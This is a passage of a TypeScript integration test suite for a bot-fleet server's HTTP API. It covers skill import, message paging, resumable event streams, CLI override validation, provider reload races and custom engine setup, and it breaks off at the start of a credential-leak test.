      const imported = await api("POST", `/api/bots/${bot.id}/skills`, { folder: dir });
      expect(imported.status).toBe(201);
      expect(imported.body.installed).toHaveLength(1);
      const skill = imported.body.installed[0];
      expect(skill.name).toBe("sentence-gap");
      expect(skill.enabled).toBe(false);
      expect(skill.source).toBe(dir);
      // the script is left on disk and named, never imported
      expect(skill.skippedFiles).toEqual(["install.sh"]);

      const listed = await api("GET", `/api/bots/${bot.id}/skills`);
      expect(listed.body.skills.map((entry: { name: string; enabled: boolean }) => [entry.name, entry.enabled])).toEqual([
        ["sentence-gap", false],
      ]);
      expect((await api("GET", `/api/bots/${bot.id}/skills/sentence-gap`)).body.text).toContain("two ASCII spaces");

      // and the enable the UI gates behind a read still works over the wire
      const enabled = await api("PATCH", `/api/bots/${bot.id}/skills/sentence-gap`, { enabled: true });
      expect(enabled.status).toBe(200);
      expect(enabled.body.skill.enabled).toBe(true);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("refuses a folder with no SKILL.md, a relative path, and a bot that does not exist", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      const empty = join(home, "agent-skills", "not-a-skill");
      mkdirSync(empty, { recursive: true });
      const missing = await api("POST", `/api/bots/${bot.id}/skills`, { folder: empty });
      expect(missing.status).toBe(422);
      expect(missing.body.error).toContain("no SKILL.md in that folder");

      const relative = await api("POST", `/api/bots/${bot.id}/skills`, { folder: "agent-skills/sentence-gap" });
      expect(relative.status).toBe(422);
      expect(relative.body.error).toContain("full path");

      expect((await api("POST", "/api/bots/does-not-exist/skills", { folder: empty })).status).toBe(404);
      // neither door named: still the GitHub door's 400, unchanged
      expect((await api("POST", `/api/bots/${bot.id}/skills`, {})).status).toBe(400);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });
});

// Hydration is one call that returns every bot's entire transcript. Over
// loopback that is right; over a phone network it is the whole problem.
describe("message pages", () => {
  /** A room whose default responder is mentions-only, posted to without any
   * mention: the user message lands and nothing answers it. That makes the
   * transcript exactly as long as we asked for — no bot turn racing the
   * assertions. */
  const seedRoom = async (count: number) => {
    const { body } = await api("GET", "/api/bots");
    const created = await api("POST", "/api/groups", { name: "Paging", memberIds: [body.bots[0].id] });
    expect(created.status).toBe(201);
    const groupId = created.body.group.id;
    // finish room setup with a mentions-only responder so no bot answers the probes
    const quiet = await api("PATCH", `/api/groups/${groupId}/setup`, {
      action: "complete",
      defaultResponder: { kind: "mentions" },
      bulletin: "",
    });
    expect(quiet.status).toBe(200);

    for (let i = 0; i < count; i++) {
      const posted = await api("POST", `/api/groups/${groupId}/messages`, { text: `page probe ${i}` });
      expect(posted.status).toBe(202);
    }
    const after = await api("GET", "/api/bots");
    return after.body.groups.find((g: { id: string }) => g.id === groupId);
  };

  it("returns the whole transcript when nothing is asked for", async () => {
    const room = await seedRoom(6);
    expect(room.messages).toHaveLength(6);
    // the original shape carries no pagination fields at all
    expect(room).not.toHaveProperty("hasMore");
  });

  it("returns only the newest n when asked", async () => {
    const full = await seedRoom(6);
    const { status, body } = await api("GET", "/api/bots?messages=2");
    expect(status).toBe(200);
    const slim = body.groups.find((g: { id: string }) => g.id === full.id);
    expect(slim.messages).toHaveLength(2);
    expect(slim.hasMore).toBe(true);
    // the newest two, not the oldest two
    expect(slim.messages.map((msg: { id: string }) => msg.id)).toEqual(
      full.messages.slice(-2).map((msg: { id: string }) => msg.id),
    );
    // and every 1:1 thread is capped by the same parameter
    expect(body.bots.every((b: { messages: unknown[] }) => b.messages.length <= 2)).toBe(true);
  });

  it("pages backwards from a message the client already holds", async () => {
    const full = await seedRoom(6);
    const fourth = full.messages[3];

    const { status, body } = await api("GET", `/api/threads/${full.threadId}/messages?before=${fourth.id}&limit=2`);
    expect(status).toBe(200);
    expect(body.messages.map((msg: { id: string }) => msg.id)).toEqual(
      full.messages.slice(1, 3).map((msg: { id: string }) => msg.id),
    );
    expect(body.hasMore).toBe(true);

    // walking back far enough reaches the top and says so
    const top = await api("GET", `/api/threads/${full.threadId}/messages?limit=200`);
    expect(top.body.hasMore).toBe(false);
    expect(top.body.messages).toHaveLength(6);
  });

  it("returns a bounded transcript window around a search result", async () => {
    const full = await seedRoom(9);
    const target = full.messages[4];
    const result = await api("GET", `/api/threads/${full.threadId}/messages?around=${target.id}&limit=5`);
    expect(result.status).toBe(200);
    expect(result.body.messages.map((message: { id: string }) => message.id)).toEqual(
      full.messages.slice(2, 7).map((message: { id: string }) => message.id),
    );
    expect(result.body.hasMore).toBe(true);
    expect((await api("GET", `/api/threads/${full.threadId}/messages?around=nope`)).status).toBe(404);
    expect((await api("GET", `/api/threads/${full.threadId}/messages?around=${target.id}&before=${target.id}`)).status).toBe(400);
  });

  it("refuses a cursor or size it cannot page from", async () => {
    const full = await seedRoom(1);
    // silently answering with the newest page would paginate in a circle
    expect((await api("GET", `/api/threads/${full.threadId}/messages?before=nope`)).status).toBe(404);
    expect((await api("GET", "/api/threads/not-a-thread/messages")).status).toBe(404);
    expect((await api("GET", "/api/bots?messages=-1")).status).toBe(400);
    expect((await api("GET", "/api/bots?messages=lots")).status).toBe(400);
    expect((await api("GET", `/api/threads/${full.threadId}/messages?limit=1.5`)).status).toBe(400);
  });

  it("404s an image on a message that has none", async () => {
    const full = await seedRoom(1);
    const res = await fetch(`${BASE}/api/threads/${full.threadId}/messages/${full.messages[0].id}/image`);
    expect(res.status).toBe(404);
  });

  it("404s an image on a conversation that does not exist, without inventing one", async () => {
    // `messagesFor` materialises and caches a ThreadState for any id it is
    // given, so an unguarded route lets a client grow that map by asking
    // for threads that were never real. The 404 is the visible half; not
    // creating the thread is the half worth having.
    const before = (await api("GET", "/api/bots")).body.bots.length;
    const res = await fetch(`${BASE}/api/threads/not-a-thread/messages/not-a-message/image`);
    expect(res.status).toBe(404);
    expect(((await res.json()) as { error: string }).error).toBe("no such conversation");
    // and the phantom thread is not now answerable as an empty conversation
    expect((await api("GET", "/api/threads/not-a-thread/messages")).status).toBe(404);
    expect((await api("GET", "/api/bots")).body.bots.length).toBe(before);
  });
});

// A phone reconnects every time it unlocks, so "what did I miss?" has to
// be answerable without re-downloading every transcript.
describe("resumable event stream", () => {
  /** any request that makes the server broadcast exactly one frame */
  const nudge = async (botId: string) => {
    const res = await api("PATCH", `/api/bots/${botId}`, { unread: true });
    expect(res.status).toBe(200);
  };

  it("hands out a cursor and numbers every frame", async () => {
    const { body } = await api("GET", "/api/bots");
    const botId = body.bots[0].id;

    const stream = await openSse(`${BASE}/api/events`);
    try {
      const hello = await stream.until((f) => f.kind === "hello");
      expect(hello.cursor).toMatch(/^[0-9a-f]{8}:\d+$/);
      // a cold connection offered no cursor, so there is nothing to resume
      expect(hello.resumed).toBe(false);

      await nudge(botId);
      await nudge(botId);
      // the PATCH response and the SSE frame travel on different sockets —
      // wait for the frames themselves rather than assuming they landed
      await stream.until(() => stream.frames.filter((f) => f.kind === "bot").length >= 2);
      const bots = stream.frames.filter((f) => f.kind === "bot");
      expect(bots[1].seq).toBeGreaterThan(bots[0].seq);
    } finally {
      stream.close();
    }
  });

  it("replays exactly what a disconnected client missed", async () => {
    const { body } = await api("GET", "/api/bots");
    const botId = body.bots[0].id;

    const first = await openSse(`${BASE}/api/events`);
    const hello = await first.until((f) => f.kind === "hello");
    await nudge(botId);
    await first.until((f) => f.kind === "bot");
    // Cursor is the last bot frame actually buffered — `until` can resolve
    // before a racing sibling lands; a phone advances past everything it saw.
    const seenSeq = Math.max(
      ...first.frames.filter((f) => f.kind === "bot").map((f) => f.seq as number),
    );
    first.close();
    const cursor = `${hello.cursor.split(":")[0]}:${seenSeq}`;

    // ...three things happen while the phone is asleep...
    await nudge(botId);
    await nudge(botId);
    await nudge(botId);

    const resumed = await openSse(`${BASE}/api/events?since=${encodeURIComponent(cursor)}`);
    try {
      // ...and an old cursor still replays them, in order, without a hydrate
      const back = await resumed.until((f) => f.kind === "hello");
      expect(back.resumed).toBe(true);
      await resumed.until((f) => f.kind === "bot" && f.seq === seenSeq + 3);
      // Ignore any fourth bot that races in after +3 before `until` returns
      // (seen on windows-latest under parallel suite load).
      const replayed = resumed.frames
        .filter((f) => f.kind === "bot" && f.seq > seenSeq && f.seq <= seenSeq + 3)
        .map((f) => f.seq);
      expect(replayed).toEqual([seenSeq + 1, seenSeq + 2, seenSeq + 3]);
    } finally {
      resumed.close();
    }
  });

  it("resumes a browser EventSource through Last-Event-ID alone", async () => {
    const { body } = await api("GET", "/api/bots");
    const botId = body.bots[0].id;

    const first = await openSse(`${BASE}/api/events`);
    const hello = await first.until((f) => f.kind === "hello");
    first.close();
    await nudge(botId);

    // the id: field is what a browser echoes back on its own reconnect
    const resumed = await openSse(`${BASE}/api/events`, { "last-event-id": hello.cursor });
    try {
      expect((await resumed.until((f) => f.kind === "hello")).resumed).toBe(true);
      await resumed.until((f) => f.kind === "bot");
    } finally {
      resumed.close();
    }
  });

  it("keeps delivering everything else when a client declines screen frames", async () => {
    const { body } = await api("GET", "/api/bots");
    const botId = body.bots[0].id;

    // a phone on cellular opts out of the live desktop captures; nothing
    // else about its stream changes
    const stream = await openSse(`${BASE}/api/events?screens=off`);
    try {
      expect((await stream.until((f) => f.kind === "hello")).resumed).toBe(false);
      await nudge(botId);
      await stream.until((f) => f.kind === "bot");
      expect(stream.frames.some((f) => f.kind === "screen")).toBe(false);
    } finally {
      stream.close();
    }
  });

  it("refuses a cursor it cannot honour instead of replaying the wrong run", async () => {
    for (const cursor of ["deadbeef:1", "12345678:999999"]) {
      const stream = await openSse(`${BASE}/api/events?since=${encodeURIComponent(cursor)}`);
      try {
        const hello = await stream.until((f) => f.kind === "hello");
        // false is the signal to hydrate — a partial replay would leave a
        // permanent hole in the client's state
        expect(hello.resumed).toBe(false);
      } finally {
        stream.close();
      }
    }
  });

  it("rejects a malformed cursor with HTTP 400", async () => {
    const res = await fetch(`${BASE}/api/events?since=not-a-cursor`);
    expect(res.status).toBe(400);
    expect(await res.json()).toMatchObject({ ok: false, error: "invalid_cursor" });
  });

  it("rejects empty or invalid kind/threadId/botId SSE filters with HTTP 400 while allowing >32 arbitrary botIds", async () => {
    for (const query of ["kind=", "threadId=", "botId=", `threadId=${"x".repeat(129)}`, "threadId=bad%20value"]) {
      const res = await fetch(`${BASE}/api/events?${query}`);
      expect(res.status).toBe(400);
      expect(await res.json()).toMatchObject({ ok: false, error: "invalid_filter" });
    }

    const manyBots = Array.from({ length: 35 }, (_, i) => `botId=${encodeURIComponent(`bot/custom ${i}`)}`).join("&");
    const stream = await openSse(`${BASE}/api/events?screens=on&${manyBots}`);
    try {
      const hello = await stream.until((f) => f.kind === "hello");
      expect(hello.resumed).toBe(false);
    } finally {
      stream.close();
    }
  });

  it("filters live and replayed SSE frames by kind and nested bot threadId", async () => {
    const firstBot = (await api("POST", "/api/bots")).body.bot;
    const secondBot = (await api("POST", "/api/bots")).body.bot;

    const stream = await openSse(
      `${BASE}/api/events?screens=off&kind=bot&threadId=${encodeURIComponent(firstBot.threadId)}`,
    );
    let resumeCursor: string;
    let firstSeenSeq = 0;
    try {
      const hello = await stream.until((f) => f.kind === "hello");
      resumeCursor = String(hello.cursor);
      await nudge(secondBot.id);
      await nudge(firstBot.id);
      const matched = await stream.until((f) => f.kind === "bot" && f.bot?.id === firstBot.id);
      firstSeenSeq = Number(matched.seq);
      expect(stream.frames.some((f) => f.kind === "bot" && f.bot?.id === secondBot.id)).toBe(false);
    } finally {
      stream.close();
    }

    await nudge(secondBot.id);
    await nudge(firstBot.id);

    const resumed = await openSse(
      `${BASE}/api/events?screens=off&kind=bot&threadId=${encodeURIComponent(firstBot.threadId)}&since=${encodeURIComponent(resumeCursor)}`,
    );
    try {
      const back = await resumed.until((f) => f.kind === "hello");
      expect(back.resumed).toBe(true);
      await resumed.until(
        (f) => f.kind === "bot" && f.bot?.id === firstBot.id && Number(f.seq) > firstSeenSeq,
      );
      expect(resumed.frames.some((f) => f.kind === "bot" && f.bot?.id === secondBot.id)).toBe(false);
    } finally {
      resumed.close();
    }
  });
});

describe("instance CLI override API", () => {
  it("round-trips a set, clear, and rejects bad input", async () => {
    // ghost is the fixture's one shadow instance (unknown driver)
    const set = await api("PATCH", "/api/instances/ghost", { cli: "/opt/ghost/wrapper sub" });
    expect(set.status).toBe(200);
    const setRow = set.body.instances.find((i: any) => i.instanceId === "ghost");
    expect(setRow.cli).toBe("/opt/ghost/wrapper sub");

    // persisted for real: the next fleet rebuild reads it back
    const cleared = await api("PATCH", "/api/instances/ghost", { cli: "" });
    expect(cleared.status).toBe(200);
    const clearedRow = cleared.body.instances.find((i: any) => i.instanceId === "ghost");
    expect(clearedRow.cli).toBeUndefined();

    expect((await api("PATCH", "/api/instances/nope", { cli: "/x" })).status).toBe(404);
    expect((await api("PATCH", "/api/instances/ghost", { cli: 42 })).status).toBe(400);
    expect((await api("PATCH", "/api/instances/ghost", { cli: "/x\ny" })).status).toBe(400);
  });

  it("echoes a path-ish name back as the only cli candidate", async () => {
    const res = await api("GET", "/api/cli-candidates?name=/opt/definitely/not/here");
    expect(res.status).toBe(200);
    expect(res.body.candidates).toEqual(["/opt/definitely/not/here"]);
    expect((await api("GET", "/api/cli-candidates?name=")).body.candidates).toEqual([]);
  });

  it("searches an engine's alias names alongside its default", async () => {
    // Clutch's driver default is `dsh` but its own build installs as `clutch`,
    // so the Engines dropdown could only ever offer the binary that runs
    // against ~/.dsh — never the one carrying Clutch's own profiles.
    //
    // The server under test is a SEPARATE process with its own PATH, so this
    // cannot plant a binary and assert on it; the widening itself is proved in
    // env-path.test.ts, which owns a controlled PATH.  What is pinned here is
    // the HTTP contract — the parameter is parsed, searched, and cannot make
    // the answer worse — and every assertion holds whatever is installed.
    const candidates = async (query: string): Promise<string[]> =>
      (await api("GET", `/api/cli-candidates?${query}`)).body.candidates;
    const bare = await candidates("name=dsh");
    const aliased = await candidates("name=dsh&aliases=clutch");
    // The default's hits still lead, in the same order: an alias adds rows, it
    // never reorders or drops what the default name already found.
    expect(aliased.slice(0, bare.length)).toEqual(bare);
    // Anything the alias finds on its own is in the union the picker asks for,
    // which is what "the alias was actually searched" means over HTTP.
    for (const path of await candidates("name=clutch")) expect(aliased).toContain(path);
    // A blank or padded list is not a name and must not widen the search.
    expect(await candidates("name=dsh&aliases=")).toEqual(bare);
    expect(await candidates("name=dsh&aliases=%20,%20")).toEqual(bare);
  });

  it("rejects an oversized cli-candidates query instead of searching it", async () => {
    // Kody review: the boundary value used to be split and spread straight into
    // the search.  It is schema-bounded now, and an over-long value is a client
    // error rather than a few thousand existsSync calls.
    const tooLong = await api("GET", `/api/cli-candidates?name=dsh&aliases=${"c".repeat(5000)}`);
    expect(tooLong.status).toBe(400);
    expect(tooLong.body).toMatchObject({ ok: false, error: "invalid_cli_candidates_query" });
    // A name long enough to be a path still fits: the head is length-bounded,
    // not shape-restricted, because a configured override IS a path.
    expect((await api("GET", `/api/cli-candidates?name=${"x".repeat(600)}`)).status).toBe(400);
    expect((await api("GET", `/api/cli-candidates?name=${"/opt/"}${"y".repeat(200)}`)).status).toBe(200);
  });

  it("reports a missing binary as a failed probe with install info", async () => {
    const res = await api("POST", "/api/cli-test", { cli: "/no/such/binary-anywhere", driver: "claudeAgent" });
    expect(res.status).toBe(200);
    expect(res.body.ok).toBe(false);
    expect(res.body.message).toContain("isn't installed");
    expect(res.body.install?.docsUrl).toBe("https://claude.com/claude-code");
  });

  it("probes the complete wrapper with fixed arguments and no inherited credentials", async () => {
    const script = join(home, "cli-wrapper-probe.mjs");
    writeFileSync(
      script,
      `if (process.argv.slice(2).join(" ") !== "fixed --version") process.exit(9);\nif (process.env.COMPOSIO_API_KEY) process.exit(8);\nconsole.log("wrapper-ok");\n`,
    );
    const cli = `${JSON.stringify(process.execPath)} ${JSON.stringify(script)} fixed`;
    const res = await api("POST", "/api/cli-test", { cli });
    expect(res.status).toBe(200);
    expect(res.body).toMatchObject({ ok: true, version: "wrapper-ok" });
  });

  it("reports excessive probe output without presenting install guidance", async () => {
    const script = join(home, "cli-noisy-probe.mjs");
    writeFileSync(script, `process.stdout.write("x".repeat(70 * 1024));\n`);
    const cli = `${JSON.stringify(process.execPath)} ${JSON.stringify(script)}`;
    const res = await api("POST", "/api/cli-test", { cli, driver: "claudeAgent" });
    expect(res.status).toBe(200);
    expect(res.body.ok).toBe(false);
    expect(res.body.message).toContain("more than 64 KiB");
    expect(res.body.install).toBeUndefined();
  });

  it("keeps the last successful dispatcher when Claude preflight blocks before launch", async () => {
    const instances = (await api("GET", "/api/instances?fresh=1")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    const claude2 = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude2");
    const bot = (await api("POST", "/api/bots")).body.bot as { id: string; threadId: string };
    const idlePoll = { timeout: winSettleMs(30_000), interval: 250 };
    const persistedTask = () => {
      const bots = JSON.parse(readFileSync(join(home, ".botfleet", "bots.json"), "utf8")) as Array<{
        id: string;
        tasks: Array<{ threadId: string; lastInstanceId?: string; resumeCursors: Record<string, unknown> }>;
      }>;
      return bots.find((candidate) => candidate.id === bot.id)?.tasks.find((task) => task.threadId === bot.threadId);
    };
    const select = async (instanceId: string, model: string) => {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId, model },
      })).status).toBe(200);
    };
    const interrupt = async () => {
      expect((await api("POST", `/api/bots/${bot.id}/interrupt`, {})).status).toBe(200);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }, idlePoll).toBe(false);
    };

    try {
      await select("claude", claude.models.default);
      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "establish a Claude cursor" })).status).toBe(202);
      await expect.poll(() => persistedTask(), { timeout: winSettleMs(10_000) }).toMatchObject({
        lastInstanceId: "claude",
        resumeCursors: { claude: expect.any(String) },
      });
      const claudeCursor = persistedTask()?.resumeCursors.claude;
      await interrupt();

      await select("claude2", claude2.models.default);
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "make the second engine current" })).status).toBe(202);
      await expect.poll(() => persistedTask()?.lastInstanceId, { timeout: winSettleMs(10_000) }).toBe("claude2");
      await interrupt();

      expect((await api("PATCH", "/api/instances/claude", { cli: fakeUnsupportedClaudeCli })).status).toBe(200);
      await select("claude", claude.models.default);
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "fail before provider launch" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }, idlePoll).toBe(false);

      expect(persistedTask()).toMatchObject({
        lastInstanceId: "claude2",
        resumeCursors: { claude: claudeCursor },
      });
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PATCH", "/api/instances/claude", { cli: FAKE_CLAUDE_CLI })).status).toBe(200);
    }
    // Three interrupt idle polls (each up to winSettleMs(30_000)) plus setup polls must fit inside the case budget.
  }, winSettleMs(120_000));

  it("does not let setup from before a provider reload dispatch or clear its successor", async () => {
    const launchLog = join(home, "fake-claude-setup-race-launches");
    const countingCli = writeFakeClaudeWrapper(
      join(home, "fake-claude-setup-race"),
      "hang",
      { keepDump: true, launchLog },
    );
    let botId = "";
    try {
      rmSync(launchLog, { force: true });
      rmSync(fakeClaudeDump, { force: true });
      expect((await api("PUT", "/api/config", { box: { token: "box_gate" } })).status).toBe(200);
      expect((await api("PATCH", "/api/instances/claude", { cli: countingCli })).status).toBe(200);
      const claude = (await api("GET", "/api/instances?fresh=1")).body.instances.find(
        (instance: { instanceId: string }) => instance.instanceId === "claude",
      );
      const bot = (await api("POST", "/api/bots")).body.bot as { id: string; threadId: string };
      botId = bot.id;
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
      })).status).toBe(200);

      boxTurnRequests = 0;
      boxTurnGate = new Promise<void>((resolve) => { releaseBoxTurnGate = resolve; });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "stale setup must not launch" })).status).toBe(202);
      await expect.poll(() => boxTurnRequests, { timeout: 5_000 }).toBe(1);

      expect((await api("PATCH", "/api/instances/claude", { fullAuto: true })).status).toBe(200);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }).toBe(false);

      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "replacement turn stays live" })).status).toBe(202);
      await expect.poll(() => boxTurnRequests, { timeout: 5_000 }).toBe(2);
      releaseBoxTurnGate?.();
      boxTurnGate = null;
      releaseBoxTurnGate = null;

      const botsJsonPath = join(home, ".botfleet", "bots.json");
      const readSuccessorPersistence = () => {
        const bots = JSON.parse(readFileSync(botsJsonPath, "utf8")) as Array<{
          id: string;
          tasks: Array<{ threadId: string; lastInstanceId?: string; resumeCursors: Record<string, unknown> }>;
        }>;
        const task = bots
          .find((candidate) => candidate.id === bot.id)
          ?.tasks.find((candidate) => candidate.threadId === bot.threadId);
        const launches = existsSync(launchLog)
          ? readFileSync(launchLog, "utf8").split("\n").filter(Boolean).length
          : 0;
        return { launches, task };
      };
      // Gate release unblocks the box and the hanging CLI; on Windows the
      // successor dispatch, markTaskDispatched, and debounced bots.json flush
      // can land several seconds later.  Read the files fresh each tick — do
      // not memoize a task snapshot — and abort in-flight bot polls before the
      // settle deadline so a hung tick cannot eat the whole window.
      await settlesWithin(
        async ({ signal }) => {
          const { launches, task } = readSuccessorPersistence();
          const cursor = task?.resumeCursors?.claude;
          if (launches !== 1) return false;
          if (task?.lastInstanceId !== "claude" || typeof cursor !== "string" || cursor.length === 0) return false;
          const live = (await api("GET", "/api/bots?messages=0", undefined, { signal })).body.bots.find(
            (candidate: { id: string }) => candidate.id === bot.id,
          );
          return live?.busy === true;
        },
        winSettleMs(10_000),
        200,
        "successor dispatch persisting lastInstanceId and claude resume cursor without a stale launch",
      );
      const settled = readSuccessorPersistence();
      expect({
        launches: settled.launches,
        lastInstanceId: settled.task?.lastInstanceId,
        cursor: settled.task?.resumeCursors.claude,
      }).toEqual({
        launches: 1,
        lastInstanceId: "claude",
        cursor: expect.any(String),
      });
    } finally {
      releaseBoxTurnGate?.();
      boxTurnGate = null;
      releaseBoxTurnGate = null;
      if (botId) {
        await api("POST", `/api/bots/${botId}/interrupt`, {});
        await api("DELETE", `/api/bots/${botId}`);
      }
      expect((await api("PATCH", "/api/instances/claude", { cli: FAKE_CLAUDE_CLI, fullAuto: false })).status).toBe(200);
      expect((await api("PUT", "/api/config", { box: { token: "" } })).status).toBe(200);
    }
  }, winSettleMs(30_000));

  it("rejects overlapping provider configuration writes", async () => {
    const slowConfigWrite = api("PUT", "/api/config", { box: { token: "box_slow" } });
    await new Promise((resolve) => setTimeout(resolve, 30));
    const overlapping = await api("PATCH", "/api/instances/ghost", { cli: "/tmp/ghost-overlap" });
    expect(overlapping.status).toBe(409);
    expect((await slowConfigWrite).status).toBe(200);
  });

  it("settles an interrupted instance reload on the actual room thread", async () => {
    let botId = "";
    let botThreadId = "";
    let roomId = "";
    let roomThreadId = "";
    try {
      // An engine a neighbouring test left reloading is still settling;
      // `unavailable` here means "asked too early", not "broken".  Poll at the
      // fleet re-probe cadence with `fresh=1` each tick so a 15s describe memo
      // cannot freeze an early `unavailable` for the whole wait (~4 probes in 8s).
      await settlesWithin(
        async ({ signal }) => {
          const instances = (
            await api("GET", "/api/instances?fresh=1", undefined, { signal })
          ).body.instances;
          return instances.find(
            (instance: { instanceId: string }) => instance.instanceId === "claude",
          )?.snapshot?.state === "available";
        },
        8_000,
        2_000,
        "the claude engine reaching available",
      );
      const claude = (await api("GET", "/api/instances")).body.instances.find(
        (instance: { instanceId: string }) => instance.instanceId === "claude",
      );
      expect(claude?.snapshot.state).toBe("available");

      const bot = (await api("POST", "/api/bots")).body.bot as { id: string; threadId: string };
      botId = bot.id;
      botThreadId = bot.threadId;
      expect((await api("PATCH", `/api/bots/${botId}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
      })).status).toBe(200);
      const room = (await api("POST", "/api/groups", {
        name: "Reload room identity",
        memberIds: [botId],
      })).body.group as { id: string; threadId: string };
      roomId = room.id;
      roomThreadId = room.threadId;
      expect((await api("PATCH", `/api/groups/${roomId}/setup`, { action: "skip" })).status).toBe(200);

      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", `/api/groups/${roomId}/messages`, { text: "hold this room turn" })).status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);

      const reload = await api("PATCH", "/api/instances/claude", { fullAuto: true });
      expect(reload.status).toBe(200);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots")).body;
        return {
          botBusy: state.bots.find((candidate: { id: string }) => candidate.id === botId)?.busy,
          roomBusyBotId: state.groups.find((candidate: { id: string }) => candidate.id === roomId)?.busyBotId,
        };
      }, { timeout: 5_000 }).toEqual({ botBusy: false, roomBusyBotId: null });

      const roomMessages = (await api("GET", `/api/threads/${roomThreadId}/messages?limit=200`)).body.messages;
      expect(roomMessages.some((message: { tool?: { name?: string } }) =>
        message.tool?.name?.includes("provider settings changed"),
      )).toBe(true);
      const botMessages = (await api("GET", `/api/threads/${botThreadId}/messages?limit=200`)).body.messages;
      expect(botMessages.some((message: { tool?: { name?: string } }) =>
        message.tool?.name?.includes("provider settings changed"),
      )).toBe(false);
    } finally {
      if (roomId) await api("DELETE", `/api/groups/${roomId}`);
      if (botId) await api("DELETE", `/api/bots/${botId}`);
      expect((await api("PATCH", "/api/instances/claude", { fullAuto: false })).status).toBe(200);
    }
  }, 30_000);

  it("creates, describes, and deletes a custom OpenAI-compatible engine", async () => {
    expect((await api("POST", "/api/instances", { name: "" })).status).toBe(400);
    expect((await api("POST", "/api/instances", { name: "Ollama", endpoint: "not-a-url" })).status).toBe(400);
    // Sixteen ids is still one too many: the route stores at most 15.
    expect((await api("POST", "/api/instances", {
      name: "Ollama",
      endpoint: "http://localhost:11434/v1",
      models: Array.from({ length: 16 }, (_, i) => `model-${i}`),
    })).status).toBe(400);
    // An EMPTY list is deliberately not a 400 any more: it is how a connection
    // says "ask the endpoint", and the driver already does exactly that.

    const created = await api("POST", "/api/instances", {
      name: "Ollama Local",
      endpoint: "http://localhost:11434/v1",
      models: ["llama3.3:70b", "mistral:latest"],
      iconUrl: "http://localhost:11434/icon.svg",
    });
    expect(created.status).toBe(201);
    expect(created.body.ok).toBe(true);
    const instanceId = created.body.instanceId;
    expect(instanceId).toContain("custom-ollama-local");

    type CustomEngineListItem = {
      instanceId: string;
      replyWaitMinutes?: number;
      displayName?: string;
      driverKind?: string;
      isCustom?: boolean;
      localModelWaitAvailable?: boolean;
      snapshot?: { state?: string; authenticated?: boolean };
      models?: { options?: Array<{ id: string }> };
    };
    const findInstance = (instances: CustomEngineListItem[], id: string): CustomEngineListItem | undefined =>
      instances.find((item) => item.instanceId === id);

    const instancesRes = await api("GET", "/api/instances");
    const found = findInstance(instancesRes.body.instances, instanceId);
    expect(found).toBeDefined();
    expect(found?.displayName).toBe("Ollama Local");
    expect(found?.driverKind).toBe("openai-compat");
    expect(found?.isCustom).toBe(true);
    expect(found?.snapshot?.state).toBe("available");
    expect(found?.snapshot?.authenticated).toBe(true);
    expect(found?.models?.options?.map((model) => model.id)).toEqual(["llama3.3:70b", "mistral:latest"]);
    expect(found?.localModelWaitAvailable).toBe(true);

    expect((await api("PATCH", `/api/instances/${instanceId}`, { replyWaitMinutes: 20 })).status).toBe(200);
    expect((await api("PATCH", `/api/instances/${instanceId}`, { replyWaitMinutes: 10, unexpected: true })).status).toBe(400);
    const configured = await api("GET", "/api/instances");
    expect(findInstance(configured.body.instances, instanceId)?.replyWaitMinutes).toBe(20);
    for (const invalid of [1, 4, 61, 2.5, "20"]) {
      expect((await api("PATCH", `/api/instances/${instanceId}`, { replyWaitMinutes: invalid })).status).toBe(400);
    }
    expect((await api("PATCH", `/api/instances/${instanceId}`, { replyWaitMinutes: null })).status).toBe(200);
    const reset = await api("GET", "/api/instances");
    expect(findInstance(reset.body.instances, instanceId)).not.toHaveProperty("replyWaitMinutes");

    const botRes = await api("POST", "/api/bots", {
      name: "Local Bot",
      modelSelection: { instanceId, model: "llama3.3:70b" },
    });
    expect(botRes.status).toBe(201);
    const localBotId = botRes.body.bot.id;
    expect(botRes.body.bot.modelSelection.instanceId).toBe(instanceId);

    expect((await api("DELETE", "/api/instances/claude")).status).toBe(400);
    expect((await api("DELETE", "/api/instances/openaiCompat")).status).toBe(400);
    expect((await api("DELETE", "/api/instances/opencode")).status).toBe(400);

    const deleted = await api("DELETE", `/api/instances/${instanceId}`);
    expect(deleted.status).toBe(200);
    expect(deleted.body.ok).toBe(true);

    const botsAfter = await api("GET", "/api/bots");
    const foundBot = botsAfter.body.bots.find((b: any) => b.id === localBotId);
    expect(foundBot).toBeDefined();
    expect(foundBot.modelSelection.instanceId).not.toBe(instanceId);

    const postDelete = await api("GET", "/api/instances");
    expect(postDelete.body.instances.find((i: any) => i.instanceId === instanceId)).toBeUndefined();
  }, 30_000);

  it("never leaks a workspace credential into a new custom engine's persisted config", async () => {
    // Configure a shared credential that a DIFFERENT driver's default
    // instance legitimately uses, then add a custom OpenAI-compatible
    // engine with no key of its own. Neither the live snapshot nor the
    // on-disk config for the new instance may carry that (or any other)
    // config-injected secret — only the key the user actually entered for
    // that specific instance may end up there.
